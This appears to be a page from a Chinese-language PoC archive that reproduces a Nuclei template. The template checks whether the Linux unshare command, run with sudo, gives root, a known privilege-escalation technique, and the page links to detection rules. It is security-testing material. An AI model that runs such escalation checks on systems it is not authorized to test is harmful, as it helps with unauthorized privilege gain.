---
title: 'privesc-unshare: Unshare - Privilege Escalation'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Unshare
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-unshare.yaml
biupoc_url: https://poc.biu.life/ti/aWPQ5AA9iA0Q7gwUmtfoV2T0CVneEchLhucTNiJsrva2K4GPc0Vuw_6ino6HNILokEDGVbeSdluA3Fy3sIOTg2g
references:
- https://gtfobins.org/gtfobins/unshare/
- https://detection.fyi/elastic/detection-rules/linux/privilege_escalation_unshare_namespace_manipulation/
- https://www.elastic.co/guide/en/security/8.19/prebuilt-rule-8-19-23-namespace-manipulation-using-unshare.html
- https://www.sysdig.com/blog/detecting-mitigating-cve-2022-0492-sysdig
- https://detection.fyi/elastic/detection-rules/linux/privilege_escalation_unshare_to_root_process_auditd_sequence/
- https://www.elastic.co/guide/en/security/8.19/prebuilt-rule-8-4-3-namespace-manipulation-using-unshare.html
- https://mygit.osfipin.com/release/139076779
- https://www.piwheels.org/logs/0000/1146/3624.txt
---

# privesc-unshare: Unshare - Privilege Escalation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/aWPQ5AA9iA0Q7gwUmtfoV2T0CVneEchLhucTNiJsrva2K4GPc0Vuw_6ino6HNILokEDGVbeSdluA3Fy3sIOTg2g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Unshare
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The unshare command is used to run a command in a new namespace, which can isolate various aspects of the system, such as the mount namespace, network namespace, user namespace, and more.

## PoC

```yaml
id: privesc-unshare

info:
  name: Unshare - Privilege Escalation
  author: daffainfo
  severity: high
  description: |
    The unshare command is used to run a command in a new namespace, which can isolate various aspects of the system, such as the mount namespace, network namespace, user namespace, and more.
  reference:
    - https://gtfobins.github.io/gtfobins/unshare/
  metadata:
    verified: true
    max-request: 3
  tags: code,linux,unshare,privesc,local

self-contained: true
code:
  - engine:
      - sh
      - bash
    source: |
      whoami

  - engine:
      - sh
      - bash
    source: |
      unshare whoami

  - engine:
      - sh
      - bash
    source: |
      sudo unshare whoami

    matchers-condition: and
    matchers:
      - type: word
        part: code_1_response
        words:
          - "root"
        negative: true

      - type: dsl
        dsl:
          - 'contains(code_2_response, "root")'
          - 'contains(code_3_response, "root")'
        condition: or
# digest: 4a0a0047304502204c00cedda6e892a30844593aca5a22e84ae11b8d8383d06af014137ec8d68e4f022100d99adbe5ea3920d2725643d58675088fb1102e44bad61f185f4db4370645e9c5:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_privesc-unshare-unshare-privilege-escalation.yaml`](../../pocs/2025/2025_privesc-unshare-unshare-privilege-escalation.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-unshare.yaml
- https://gtfobins.org/gtfobins/unshare/
- https://detection.fyi/elastic/detection-rules/linux/privilege_escalation_unshare_namespace_manipulation/
- https://www.elastic.co/guide/en/security/8.19/prebuilt-rule-8-19-23-namespace-manipulation-using-unshare.html
- https://www.sysdig.com/blog/detecting-mitigating-cve-2022-0492-sysdig
- https://detection.fyi/elastic/detection-rules/linux/privilege_escalation_unshare_to_root_process_auditd_sequence/
- https://www.elastic.co/guide/en/security/8.19/prebuilt-rule-8-4-3-namespace-manipulation-using-unshare.html
- https://mygit.osfipin.com/release/139076779
- https://www.piwheels.org/logs/0000/1146/3624.txt
